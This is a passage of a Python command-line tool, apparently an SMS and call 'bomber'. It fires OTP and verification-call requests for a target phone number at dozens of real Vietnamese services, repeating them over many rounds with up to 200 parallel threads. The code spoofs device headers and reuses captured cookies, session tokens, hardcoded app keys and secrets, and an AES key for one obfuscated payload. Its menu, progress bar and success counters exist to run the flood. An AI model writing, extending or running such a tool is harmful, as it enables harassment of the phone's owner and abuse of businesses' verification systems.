        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8",
        "accept-language": "vi,en-US;q=0.9,en;q=0.8",
        "user-agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
        "referer": "https://vayxanh.com/",
    }
    x_request_id = generate_request_id()
    headers_post = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "vi,en-US;q=0.9,en;q=0.8",
        "content-type": "application/json;charset=utf-8",
        "origin": "https://lk.vayxanh.com",
        "referer": f"https://lk.vayxanh.com/?phone={phone}&amount=2000000&term=7",
        "user-agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
        "x-request-id": x_request_id,
    }
    try:
        params = {
            "phone": phone,
            "amount": "2000000",
            "term": "7",
            "utm_source": "direct_vayxanh",
            "utm_medium": "organic",
            "utm_campaign": "direct_vayxanh",
            "utm_content": "mainpage_submit",
        }
        response_get = requests.get(
            "https://lk.vayxanh.com/",
            params=params,
            cookies=cookies,
            headers=headers_get,
            timeout=15,
        )
        cookies.update(response_get.cookies.get_dict())
        json_data = {
            "data": {
                "phone": phone,
                "code": "resend",
                "channel": "ivr",
            }
        }
        r_post = requests.post(
            "https://lk.vayxanh.com/api/4/client/otp/send",
            cookies=cookies,
            headers=headers_post,
            json=json_data,
            timeout=15,
        )

        _log("Vayxanh", r_post.status_code < 400, r_post.status_code)

    except Exception as e:
        _log("Vayxanh", False, err=e)


def otp5():
    device_imei = str(uuid.uuid4()).upper()
    gcm_token = f"dzaa728IrE_kkqJ5sQL6AA:APA91b{generate_random_string(100)}"
    payload = {
        "app_type": 3,
        "version_code": "250610",
        "platform": 2,
        "token": "",
        "acc": "",
        "device_imei": device_imei,
        "app_customer_type": "",
        "role_id": "",
        "soft_version": 1,
        "phone": phone,
        "gcm_device_token": gcm_token,
        "device_name": "iPhone",
        "device_os_version": "18.1",
    }
    boundary = "8xzARb1t44ub1hGtY7yvCTqHT5gy_u__cb_BGvz4RvvzDoO-tWSfycUO3BM4I9m7hs4eQu"
    body = (
        f'--{boundary}\r\ncontent-disposition: form-data; name="q"\r\n\r\n'
        f"{json.dumps(payload)}\r\n--{boundary}--\r\n"
    )
    headers = {
        "Host": "spj.daukhimiennam.com",
        "User-Agent": "G24H/250610 CFNetwork/1568.200.51 Darwin/24.1.0",
        "Connection": "keep-alive",
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "vi-VN,vi;q=0.9",
        "Accept-Encoding": "gzip, deflate, br",
        "Content-Type": f"multipart/form-data; boundary={boundary}",
    }
    try:
        r = requests.post(
            "https://spj.daukhimiennam.com/api/customer/generateOTP",
            headers=headers,
            data=body.encode("utf-8"),
        )
        _log("otp5", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("otp5", False, err=e)


def call1():
    def fix_b64(s):
        s = re.sub(r"[^a-zA-Z0-9+/=]", "", s)
        missing_padding = len(s) % 4
        if missing_padding:
            s += "=" * (4 - missing_padding)
        return s

    def decrypt(data_b64, key, iv):
        try:
            raw = base64.b64decode(fix_b64(data_b64))
            cipher = AES.new(key, AES.MODE_CBC, iv)
            decrypted = cipher.decrypt(raw)
            try:
                return unpad(decrypted, 16).decode("utf-8")
            except:
                return decrypted.decode("utf-8", errors="ignore").strip()
        except Exception as e:
            return f"err:{e}"

    def encrypt(data_dict, key, iv):
        js_str = json.dumps(data_dict, separators=(",", ":")).encode("utf-8")
        cipher = AES.new(key, AES.MODE_CBC, iv)
        ct_bytes = cipher.encrypt(pad(js_str, 16))
        return base64.b64encode(ct_bytes).decode("utf-8")

    key = b"QALMuZOyJUkyzoVw"
    iv = b"nNCUynBrwFMqgTUC"
    headers = {
        "Host": "keepch.catsoutofbags.com",
        "Content-Type": "application/json; charset=utf-8",
        "User-Agent": "okhttp/4.12.0",
        "nqab": "mMxsEAnmSHyMXWsP",
        "groawfq": "qdowvh",
    }
    headers.update(random_headers())
    payload = {
        "brhawjd": {
            "rvdw": "mMxsEAnmSHyMXWsP",
            "zbwpc": "android",
            "hzdajc": "1.25.21",
            "vfnmdgb": 10,
            "pjz": "com.hours.money",
            "otvlqiwf": "app",
            "wgdqu": "1697bf584f3e23536b27c31b5cb893b3",
            "xntfmn": "",
            "ydu": {
                "vjq": "samsung",
                "nnv": "9",
                "rdwiqbvt": "28",
                "yljv": "SM-S9280",
                "qesoj": "f3b8959d4cc4ed14",
                "vjpot": "5aef5e0f-43dc-427d-b0e8-f1cb4ada62e6",
            },
            "kmpnybt": 1,
            "hpiptgew": 1,
            "gdbxdcj": 1,
            "uhucyq": 1,
        },
        "twh": {"azznw": "VOICE", "kgzekcyl": phone},
    }
    service_data = encrypt(payload, key, iv)
    try:
        r = requests.post(
            "https://keepch.catsoutofbags.com/userlogin/transmit/user-text",
            json={"serviceData": service_data},
            headers=headers,
            verify=False,
        )
        _log("call1", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("call1", False, err=e)












def king12():
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "vi-VN",
        "content-type": "application/json; charset=UTF-8",
        "origin": "https://booking.vinwonders.com",
        "priority": "u=1, i",
        "sec-ch-ua": '"Chromium";v="130", "Google Chrome";v="130", "Not?A_Brand";v="99"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "cross-site",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0.0.0 Safari/537.36",
    }
    json_data = {
        "channel": 10,
        "UserName": phone,
        "Type": 1,
        "OtpChannel": 1,
    }
    response = requests.post(
        "https://booking-identity-api.vinpearl.com/api/frontend/externallogin/send-otp",
        headers=headers,
        json=json_data,
    )


def otp9():
    cookies = {
        "_cfuvid": "IbrAhg9ruybk5tvcyo2YDibVieT0lAMzt5HRVyDkd8U-1748153577558-0.0.1.1-604800000"
    }
    headers = {
        "host": "api8.viettelpay.vn",
        "content-type": "application/json",
        "accept": "*/*",
        "app-version": "8.8.28",
        "product": "VIETTELPAY",
        "type-os": "ios",
        "accept-encoding": "gzip;q=1.0, compress;q=0.5",
        "accept-language": "vi",
        "imei": "70B0EA3D-7FC0-45BA-8303-E83D802C004B",
        "device-name": "iPhone",
        "user-agent": "Viettel Money/8.8.28 (com.viettel.viettelpay; build:2; iOS 18.3.2) Alamofire/4.9.1",
        "os-version": "18.3.2",
        "authority-party": "APP",
    }
    try:
        r = requests.post(
            "https://api8.viettelpay.vn/customer/v2/accounts/register",
            cookies=cookies,
            headers=headers,
            json={"identityType": "msisdn", "type": "REGISTER", "identityValue": phone},
            timeout=20,
            verify=False,
        )
        _log("otp9", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("otp9", False, err=e)


def otp10():
    url = "https://ila.edu.vn/tieng-anh-cho-be/"
    data = {
        "_token": "1E2zdp7RyeUPUAsdnY7dL7lvzbLkAWvJX0FQQehr",
        "_session_key": "7Sy0Wy6WjNVLqdbSAz5LKjKn1mNxlRvsEUAoQ6Vy",
        "formSubmit": "formAbove",
        "phone_formAbove": phone,
        "fullname_formAbove": "KH",
        "program_formAbove": "EY-J",
        "city_id_formAbove": "20",
        "center_id_formAbove": "24",
    }
    try:
        r = requests.post(url, data=data, timeout=10)
        if r.status_code in (200, 406):
            _log("otp10", True, r.status_code)
            return
        s = requests.Session()
        r = s.get(url, timeout=10)
        token = re.search(r'name="_token"\s+value="([^"]+)"', r.text)
        if not token:
            _log("otp10", False, r.status_code)
            return
        skey = re.search(r'name="_session_key"\s+value="([^"]+)"', r.text)
        data["_token"] = token.group(1)
        data["_session_key"] = skey.group(1) if skey else ""
        r = s.post(url, data=data, timeout=10)
        _log("otp10", r.status_code in (200, 406), r.status_code)
    except Exception as e:
        _log("otp10", False, err=e)


def vay_muon():
    headers = {
        "accept": "application/json, text/plain, */*",
        "accept-language": "vi-VN,vi;q=0.9,en-US;q=0.8,en;q=0.7",
        "access-control-allow-origin": "*",
        "content-type": "application/json",
        "order-channel": "1",
        "origin": "https://nhathuoclongchau.com.vn",
        "priority": "u=1, i",
        "referer": "https://nhathuoclongchau.com.vn/",
        "sec-ch-ua": '"Not/A)Brand";v="8", "Chromium";v="126", "Opera";v="112"',
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-site",
        "user-agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 OPR/112.0.0.0",
        "x-channel": "EStore",
    }
    json_data = {
        "phoneNumber": phone,
        "otpType": 1,
        "fromSys": "WEBKHLC",
    }
    try:
        response = requests.post(
            "https://api.nhathuoclongchau.com.vn/lccus/is/user/new-send-verification",
            headers=headers,
            json=json_data,
            timeout=15,
        )
    except:
        pass


def fptshop():

    headers = {
        "sec-ch-ua": '"Not/A)Brand";v="8", "Chromium";v="126", "Opera";v="112"',
        "sec-ch-ua-mobile": "?0",
        "apptenantid": "E6770008-4AEA-4EE6-AEDE-691FD22F5C14",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/126.0.0.0 Safari/537.36 OPR/112.0.0.0",
        "Content-Type": "application/json",
        "Referer": "https://fptshop.com.vn/",
        "order-channel": "1",
        "sec-ch-ua-platform": '"Windows"',
    }
    json_data = {"fromSys": "WEBKHICT", "otpType": 0, "phoneNumber": phone}
    _req('fptshop', "POST", 'https://papi.fptshop.com.vn/gw/is/user/new-send-verification', headers=headers, json=json_data)




def vinfastescooter():

    headers = {
        "Host": "escooter-api.vinfast.vn",
        "content-type": "application/json",
        "accept": "application/json",
        "app_version": "2.25.0",
        "accept-language": "vi-VN",
        "platform": "Ios",
        "player_id": "8e6a098f-aeac-4c62-94a2-fd361c2a5f74",
        "user-agent": "eScooter/2024.1213.1812 CFNetwork/1335.0.3.4 Darwin/21.6.0",
        "client_id": "IOS00000009GNY9TB9YXKKY809QRK5SH",
        "device_id": "59A17FFC-EABF-42F6-B692-E2FC7CC39CEC",
        "os_version": "ios15.8.2",
        "client_secret": "IOS00009GNY9TB9YXKKY809QRK5SH9012345678901234567890123456789654",
        "device_model": 'Iphone 4.7"',
    }
    try:
        r = requests.post(
            "https://escooter-api.vinfast.vn/api-gateway/otp-management/v1.0/otp/generate",
            headers=headers,
            json={"type": "REGISTRATION", "mobile_number": phone},

        )
        _log("vinfastescooter", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("vinfastescooter", False, err=e)


def tv360():
    cookies = {
        "device-id": "s%3Awap_bd36142f-3f9e-48b7-8702-eaf24eee85b2.E7UHat%2BZVBxnrbp3QBamQj%2FOFe%2FIWM9r5jvcJXWNJTQ",
        "shared-device-id": "wap_bd36142f-3f9e-48b7-8702-eaf24eee85b2",
        "_ga": "GA1.1.326740773.1748097972",
    }
    headers = {
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "vi-VN,vi;q=0.9",
        "Connection": "keep-alive",
        "Content-Type": "application/json",
        "Origin": "http://tv360.vn",
        "Referer": "http://tv360.vn/login?r=http%3A%2F%2Ftv360.vn%2F",
        "User-Agent": "Mozilla/5.0 (Linux; Android 6.0; Nexus 5 Build/MRA58N) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/136.0.0.0 Mobile Safari/537.36",
        "startTime": "1748148834187",
        "tz": "Asia/Saigon",
    }
    try:
        r = requests.post(
            "http://tv360.vn/public/v1/auth/get-otp-login",
            cookies=cookies,
            headers=headers,
            json={"msisdn": phone},
            verify=False,
        )
        _log("tv360", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("tv360", False, err=e)


def vhome():

    headers = {
        "host": "vcloudapi.innoway.vn",
        "accept": "*/*",
        "content-type": "application/json",
        "appkey": "nlaDOC8uS6Xn7L0JIcPD",
        "user-agent": "VTHome/2 CFNetwork/3826.400.120 Darwin/24.3.0",
        "appsecret": "yKeMoImiHp9DUXxoGpERza31xSyCWunW",
        "traceparent": "00-F1D0BD06A5534C8BB05BE6FD5D1A0066-0000000000000000-01",
        "accept-language": "vi-VN,vi;q=0.9",
        "accept-encoding": "gzip, deflate, br",
    }
    try:
        r = requests.post(
            "https://vcloudapi.innoway.vn/api/app/otp/vhome",
            headers=headers,
            json={"otp_type": "register", "phone": phone},

        )
        _log("vhome", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("vhome", False, err=e)


def sms24():
    headers = {
        "Accept": "application/json",
        "Content-Type": "application/json; charset=utf-8",
        "Accept-Language": "vi-VN",
        "Site-Id": "3",
        "Cache-Control": "no-cache",
        "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
    }
    try:
        r = requests.post(
            "https://api.vayvnd.net/v2/users/password-reset",
            headers=headers,
            json={
                "login": phone,
                "trackingId": "h7blInO8MLU8RzAcwH9w5VExPLv71ZvhkAlVwj5Mh7wjCLPgxWubUfWQTRHQw39q",
            },
            timeout=20,
        )
        _log("sms24", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("sms24", False, err=e)


def otp6():
    device_id = str(uuid.uuid4())
    headers1 = {
        "Host": "service3.edupia.vn",
        "accept": "*/*",
        "content-type": "application/json",
        "x-unity-version": "2020.3.48f1",
        "user-agent": "MonkeyJunior/410000799 CFNetwork/1335.0.3.4 Darwin/21.6.0",
        "accept-language": "vi-VN,vi;q=0.9",
        "access-control-allow-origin": "*",
    }
    json_data1 = {
        "app_code": "edupia_cap1",
        "app_version": "4.4.28",
        "device_os": "Other",
        "device_model": "iOS1582",
        "user_agent": "",
        "device_id": device_id,
        "device_name": "thanh",
        "ip": "",
        "user_id": 0,
        "ApiCache": {
            "ip_cache": {
                "client_ip": "",
                "client_ip_long": "",
                "country_code": "",
                "country_name": "",
                "region_name": "",
                "latitude": "",
                "longitude": "",
                "time_zone": "",
                "zip_ocd": "",
            }
        },
        "file": [],
        "parent_name": "dat sen",
        "phone": phone,
        "product_type": "1",
        "deviceId": "",
        "source_register": "App C1",
        "campaign_name": "Inhouse_Edupia TH App_Học_thử_V2_đăng_ký",
        "product_register": -1,
        "username": "",
        "utm_source": "",
    }
    cookies2 = {
        "_ga": "GA1.2.1688129155.1735460145",
        "_gid": "GA1.2.1381524696.1735460145",
    }
    headers2 = {
        "Host": "api-cms-core.edupia.vn",
        "accept": "*/*",
        "content-type": "application/json",
        "x-unity-version": "2020.3.48f1",
        "User-Agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 18_1 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/18.1 Mobile/15E148 Safari/604.1",
        "accept-language": "vi-VN,vi;q=0.9",
        "access-control-allow-origin": "*",
    }
    json_data2 = {
        "app_code": "edupia_cap1",
        "app_version": "4.4.28",
        "device_os": "Other",
        "device_model": "iOS1582",
        "user_agent": "Mozilla/5.0 (iPhone; CPU iPhone OS 15_8_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Mobile/15E148",
        "device_id": device_id,
        "device_name": "thanh",
        "ip": "",
        "user_id": 0,
        "ApiCache": {
            "ip_cache": {
                "client_ip": "",
                "client_ip_long": "",
                "country_code": "",
                "country_name": "",
                "region_name": "",
                "latitude": "",
                "longitude": "",
                "time_zone": "",
                "zip_ocd": "",
            }
        },
        "file": [],
        "phone": phone,
        "operation": 3,
    }
    try:
        r = requests.post(
            "https://api-cms-core.edupia.vn/api/v2/authentication/get-vcode",
            cookies=cookies2,
            headers=headers2,
            json=json_data2,
        )
        _log("otp6", r.status_code < 400, r.status_code)
    except Exception as e:
        _log("otp6", False, err=e)


functions = [
    call22,
    otp22,
    sou1,
    otp2,
    otp11,
    p,
    pp,
    call1,
    otp7,
    sms1,
    ila,
    king,
    king1,
    king2,
    king3,
    vinwonders,
    viettelpost,
    vttelecom,
    fptshop,
    tv360,
    vhome,
    debug_request,
    king4,
    king6,
    vtmoney,
    vtsolution,
    aio,
    bibo,
    vinfastescooter,
    king7,
    king8,
    ppppp,
    ppppppp,
    sms2,
    sms24,
    sms5,
    uudai,
    call10,
    king12,
    king13,
    unica,
    vay_muon,
    otp5,
    otp,
    otp6,
    otp9,
    otp10,

]


# ================== GIAO DIEN CLI (MENU) ==================

WORKERS = 40
DELAY_BETWEEN_ROUNDS = 0.0
MENU_WIDTH = 48

LAST_RUN = {
    "phone": "",
    "rounds": 0,
    "total": 0,
    "seconds": 0,
    "stopped": False,
    "services": 0,
}


class _Screen:
    """Ve lai man hinh tai cho: khong bao gio in chong banner / menu."""

    def __init__(self, stream=None):
        self.stream = stream or sys.stdout
        self.tty = bool(getattr(self.stream, "isatty", lambda: False)())
        self._first = True
        self.last_rows = 0  # so dong noi dung da ve lan gan nhat (menu)

    @staticmethod
    def cols(default=48):
        try:
            c = shutil.get_terminal_size((default, 24)).columns
        except Exception:
            c = default
        return max(20, min(48, c - 1))

    @staticmethod
    def rows(default=24):
        try:
            return shutil.get_terminal_size((100, default)).lines
        except Exception:
            return default

    def draw(self, lines, prompt=""):
        if self.tty:
            # lan dau: xoa han (ke ca phan cuon); cac lan sau: ve tu dong 1 va ghi de
            buf = ["\033[2J\033[H"] if self._first else ["\033[H"]
            self._first = False
            for ln in lines:
                buf.append(ln + "\033[K\n")
            if prompt:
                buf.append(prompt + "\033[K")
            buf.append("\033[J")
            try:
                self.stream.write("".join(buf))
                self.stream.flush()
            except Exception:
                pass
        else:
            try:
                self.stream.write("\n".join(lines) + prompt + "\n")
                self.stream.flush()
            except Exception:
                pass
        self.last_rows = len(lines)

    def clear_from(self, row):
        """Xoa tu dong `row` (1-based) toi cuoi man hinh, giu nguyen phan tren."""
        if self.tty:
            try:
                self.stream.write(f"\033[{max(1, int(row))};1H\033[J")
                self.stream.flush()
            except Exception:
                pass


_SCREEN = _Screen()
_MAIN_PROMPT = "  Chon: "


class _Panel:
    """Vung noi dung duoi menu.

    Ve lai tai cho theo toa do tuyet doi: menu phia tren giu nguyen,
    moi lan chay lai chi vung nay duoc xoa / ve lai, man hinh khong bi cuon.
    """

    def __init__(self, stream=None):
        self.out = stream if stream is not None else sys.stdout
        self.tty = bool(getattr(self.out, "isatty", lambda: False)())
        if self.tty:
            self.top = max(1, _SCREEN.last_rows + 1)
            # chua du 1 dong trong duoi cung de Enter khong lam cuon menu
            self.height = max(1, _SCREEN.rows() - self.top)
        else:
            self.top = 1
            self.height = 0
        self._n = 0

    def show(self, lines):
        lines = list(lines)
        if not self.tty:
            for ln in lines:
                try:
                    self.out.write(ln + "\n")
                except Exception:
                    pass
            try:
                self.out.flush()
            except Exception:
                pass
            return
        lines = lines[:self.height]
        buf = [f"\033[{self.top};1H\033[J"]
        for i, ln in enumerate(lines):
            if i:
                buf.append("\n")
            buf.append(ln + "\033[K")
        try:
            self.out.write("".join(buf))
            self.out.flush()
        except Exception:
            pass
        self._n = len(lines)


def _menu_w():
    """Do rong thanh sep: tu co theo cua so terminal (tranh bi xuong dong)."""
    return _SCREEN.cols(MENU_WIDTH)


def _sep_line(ch="="):
    return CYAN + ch * _menu_w() + RESET


def _sep(ch="="):
    print(_sep_line(ch))


def _screen_lines(title, body):
    """Khung man hinh chuan: logo + sep + tieu de + sep + noi dung + sep."""
    lines = ["\033[92m" + ln + "\033[0m" for ln in _logo_lines()]
    lines.append("")
    lines.append(_sep_line())
    lines.append(f"  {BOLD}{title}{RESET}")
    lines.append(_sep_line())
    lines.extend(body)
    lines.append(_sep_line())
    return lines


def _service_list():
    """Danh sach dich vu."""
    return list(functions)


def _call_wrapper(func):
    name = getattr(func, "__name__", "?")
    try:
        func()
    except Exception as e:
        _log(name, False, err=str(e))
    finally:
        with _LOG_LOCK:
            STATS["calls"] += 1


def _ask(text, default=""):
    try:
        v = input(text).strip()
    except EOFError:
        return ""
    return v if v else default


def _read_line(prompt="> "):
    """Doc 1 dong; tra ve None neu het input (EOF)."""
    try:
        return input(prompt).strip()
    except EOFError:
        return None
    except KeyboardInterrupt:
        print()
        return ""


def _pause(msg="  Nhan Enter de quay lai menu..."):
    try:
        input(msg)
    except (EOFError, KeyboardInterrupt):
        print()


def _is_phone_token(tok):
    t = tok.lstrip("+")
    return len(t) >= 9 and t.isdigit()


def _parse_quick_line(line):
    """Doc dong 'sdt so_lan' -> (sdt, lan) hoac None."""
    parts = (line or "").split()
    if not parts or not _is_phone_token(parts[0]):
        return None
    sdt = parts[0]
    lan = 10
    if len(parts) > 1 and parts[1].isdigit() and int(parts[1]) >= 1:
        lan = int(parts[1])
    return sdt, lan


def _menu_draw():
    body = [
        f"  {GREEN}[1]{RESET} Bat dau chay tool",
        f"  {GREEN}[2]{RESET} Chay nhanh (nhap 1 dong: sdt so_lan)",
        f"  {GREEN}[3]{RESET} Chon rieng tung dich vu ({len(_service_list())} dich vu)",
        f"  {GREEN}[4]{RESET} Tuy chon  (luong: {WORKERS}, nghi: {DELAY_BETWEEN_ROUNDS:g}s)",
        f"  {GREEN}[5]{RESET} Huong dan su dung",
        f"  {GREEN}[6]{RESET} Thong ke phien chay gan nhat",
        f"  {RED}[0]{RESET} Thoat",
    ]
    title = f"MENU CHINH    {YELLOW}K-TB CLI{RESET}"
    _SCREEN.draw(_screen_lines(title, body), _MAIN_PROMPT)


def _menu_restore_prompt():
    """Chay xong: chi xoa vung tien trinh duoi menu + ve lai dong nhac. Menu giu nguyen."""
    if _SCREEN.tty:
        _SCREEN.clear_from(_SCREEN.last_rows + 1)
        try:
            _SCREEN.stream.write(_MAIN_PROMPT)
            _SCREEN.stream.flush()
        except Exception:
            pass
    else:
        # khong phai terminal: in lai menu cho gon (nhu cu)
        _menu_draw()


def _ask_phone_and_count():
    while True:
        sdt = _ask(f"  {BOLD}So dien thoai{RESET} (bo trong = quay lai): ")
        if not sdt:
            return None
        token = sdt.split()[0]
        if not _is_phone_token(token):
            print(f"  {RED}Sai so dien thoai, nhap lai (vd 0912345678).{RESET}")
            continue
        raw = _ask(f"  {BOLD}So lan lap{RESET} [10]: ", "10")
        try:
            lan = int(raw.split()[0])
            if lan < 1:
                lan = 1
        except (ValueError, IndexError):
            lan = 10
        return token, lan


def _choose_service():
    svcs = _service_list()
    body = []
    for i, fn in enumerate(svcs, 1):
        name = getattr(fn, "__name__", "?")
        body.append(f"  {GREEN}{i:>2}.{RESET} {name}")
    title = f"CHON DICH VU  (0 = quay lai, {YELLOW}all{RESET} = tat ca)"
    _SCREEN.draw(_screen_lines(title, body), "  Chon: ")
    raw = _read_line("")
    if raw is None:
        return None
    raw = raw.strip().lower()
    if raw == "all":
        return svcs
    if raw in ("", "0"):
        return None
    if raw.isdigit():
        idx = int(raw)
        if 1 <= idx <= len(svcs):
            return [svcs[idx - 1]]
    print(f"  {RED}Lua chon khong hop le.{RESET}")
    return None


def _options_menu():
    global WORKERS, DELAY_BETWEEN_ROUNDS
    while True:
        body = [
            f"  {GREEN}[1]{RESET} So luong luong chay song song : {WORKERS}",
            f"  {GREEN}[2]{RESET} Nghi giua cac vong (giay)     : {DELAY_BETWEEN_ROUNDS:g}",
            f"  {RED}[0]{RESET} Quay lai",
        ]
        _SCREEN.draw(_screen_lines("TUY CHON", body), "  Chon: ")
        c = _read_line("")
        if c is None:
            return
        c = c.strip()
        if c == "1":
            v = _read_line(f"  Nhap so luong (1-200) [{WORKERS}]: ")
            if v is None:
                return
            v = v.strip()
            if v.isdigit() and 1 <= int(v) <= 200:
                WORKERS = int(v)
                print(f"  {GREEN}Da dat luong = {WORKERS}{RESET}")
            else:
                print(f"  {RED}Khong hop le.{RESET}")
            time.sleep(0.6)
        elif c == "2":
            v = _read_line(f"  Nhap so giay [{DELAY_BETWEEN_ROUNDS:g}]: ")
            if v is None:
                return
            try:
                d = float(v.strip())
                if d < 0:
                    d = 0.0
                DELAY_BETWEEN_ROUNDS = d
                print(f"  {GREEN}Da dat nghi = {DELAY_BETWEEN_ROUNDS:g}s{RESET}")
            except ValueError:
                print(f"  {RED}Khong hop le.{RESET}")
            time.sleep(0.6)
        elif c in ("", "0"):
            return
        else:
            print(f"  {RED}Lua chon khong hop le.{RESET}")
            time.sleep(0.6)


def _guide():
    body = [
        f"  {GREEN}[1]{RESET} Bat dau chay tool",
        "     - Nhap so dien thoai (vd 0912345678)",
        "     - Nhap so lan lap (moi vong goi toan bo dich vu)",
        f"  {GREEN}[2]{RESET} Chay nhanh",
        "     - Nhap 1 dong: sdt so_lan   (vd 0912345678 10)",
        f"  {GREEN}[3]{RESET} Chon dich vu",
        "     - Chi chay 1 dich vu duoc chon (hoac 'all' = tat ca)",
        f"  {GREEN}[4]{RESET} Tuy chon",
        "     - Doi so luong luong chay song song / nghi giua cac vong",
        f"  {GREEN}[6]{RESET} Thong ke phien chay gan nhat",
        "",
        "  - Dang chay muon dung: bam Ctrl+C, no dung va ve menu",
        f"  - Thanh tien trinh kieu apt: {GREEN}Progress: [#####-----] 33%{RESET} + toc do/ETA",
        "  - Cuoi phien se co bang tong ket: OK / LOI / so lan goi / thoi gian",
    ]
    _SCREEN.draw(_screen_lines("HUONG DAN SU DUNG", body), "  Nhan Enter de quay lai...")
    _read_line("")


def _stats_screen():
    body = []
    if not LAST_RUN["phone"]:
        body.append("  Chua chay lan nao.")
    else:
        m, s = divmod(int(LAST_RUN["seconds"]), 60)
        st = f"{YELLOW}DUNG GIUA CHUNG{RESET}" if LAST_RUN["stopped"] else f"{GREEN}XONG{RESET}"
        body = [
            f"  SDT          : {GREEN}{LAST_RUN['phone']}{RESET}",
            f"  Trang thai   : {st}",
            f"  Vong         : {LAST_RUN['rounds']}/{LAST_RUN['total']}",
            f"  Dich vu      : {LAST_RUN['services']}",
            f"  {GREEN}OK{RESET}           : {STATS['ok']}",
            f"  {RED}LOI{RESET}          : {STATS['fail']}",
            f"  Goi          : {STATS['calls']}",
            f"  Thoi gian    : {m}m {s}s",
        ]
    _SCREEN.draw(_screen_lines("THONG KE PHIEN CHAY GAN NHAT", body),
                 "  Nhan Enter de quay lai...")
    _read_line("")


class _Progress:
    """Thanh tien trinh kieu apt/pacman: Progress: [#####-----] 33% + dong toc do/ETA."""

    def __init__(self, total, out=None, interval=0.05, panel=None, head=""):
        self.total = max(1, int(total))
        self.done = 0
        self.out = out if out is not None else sys.stdout
        self.tty = bool(getattr(self.out, "isatty", lambda: False)())
        self.interval = interval if self.tty else 2.0
        self._last = 0.0
        self._start = time.time()
        cols = 100
        try:
            cols = shutil.get_terminal_size((100, 24)).columns
        except Exception:
            pass
        self.width = max(12, min(40, cols - 24))
        self.panel = panel
        self.head = head

    @staticmethod
    def _clock(sec):
        sec = max(0, int(sec))
        return f"{sec // 60:02d}:{sec % 60:02d}"

    def _compose(self, prog_line, stat_line):
        """Xep dong theo chieu cao con lai (man hinh thap thi bo bot sep/header)."""
        h = self.panel.height
        head = [self.head] if isinstance(self.head, str) else list(self.head or [])
        lines = []
        if h >= 6:
            lines.append(_sep_line())
        if h >= 5:
            lines.extend(head)
        elif h == 4 and head:
            lines.append(head[0])
        lines.append(prog_line)
        lines.append(stat_line)
        if h >= 6:
            lines.append(_sep_line())
        return lines[:h]

    def _render(self, extra="", final=False):
        frac = min(1.0, self.done / self.total)
        pct = int(frac * 100)
        filled = int(frac * self.width)
        bar_fill = "#" * filled
        bar_empty = "-" * (self.width - filled)
        with _LOG_LOCK:
            ok = STATS["ok"]
            fail = STATS["fail"]
        elapsed = max(0.001, time.time() - self._start)
        speed = self.done / elapsed
        eta = (self.total - self.done) / speed if speed > 0 else 0.0

        tag = extra.strip() if extra else "Dang chay"
        # 1 dong: vong chay + Progress: [#####-----]  33%
        line2 = (f"  {WHITE}{tag}{RESET}  "
                 f"{YELLOW}{BOLD}Progress:{RESET} "
                 f"{YELLOW}[{RESET}{YELLOW}{bar_fill}{RESET}"
                 f"{DIM}{bar_empty}{RESET}{YELLOW}]{RESET}"
                 f"  {YELLOW}{BOLD}{pct:3d}%{RESET}")
        # dong duoi: toc do (trai) + OK/LOI + ETA (phai)
        line3 = (f"  {DIM}{speed:5.1f} lan/s{RESET}"
                 f"   {GREEN}OK {ok}{RESET}  {RED}LOI {fail}{RESET}"
                 f"   {DIM}{self.done}/{self.total}{RESET}"
                 f"   {DIM}ETA {self._clock(eta)}{RESET}")

        if self.panel is not None and self.panel.tty:
            self.panel.show(self._compose(line2, line3))
            return

        if self.tty:
            if final:
                self.out.write(f"\r\x1b[K{line2}\n")
                self.out.write(f"\r\x1b[K{line3}\n")
            else:
                self.out.write(f"\r\x1b[K{line2}\n")
                self.out.write(f"\r\x1b[K{line3}")
                self.out.write("\x1b[1A\r")
        else:
            # khong phai terminal: moi lan cap nhat in 1 dong gon
            self.out.write(f"{line2}  {DIM}{self.done}/{self.total}{RESET}"
                           f"  {GREEN}OK {ok}{RESET}  {RED}LOI {fail}{RESET}"
                           f"  {DIM}ETA {self._clock(eta)}{RESET}\n")
        self.out.flush()

    def update(self, step=1, extra="", force=False):
        self.done += step
        now = time.time()
        if not force and now - self._last < self.interval:
            return
        self._last = now
        self._render(extra)

    def close(self, extra=""):
        # dang ve trong panel (menu giu nguyen): khong can ve lai lan cuoi,
        # bang tong ket se thay the ngay vung nay
        if self.panel is not None and self.panel.tty:
            return
        self._render(extra, final=True)


class _SilentStdout:
    """Chan cac dong print le trong luc dang chay (chi de thanh tien trinh)."""

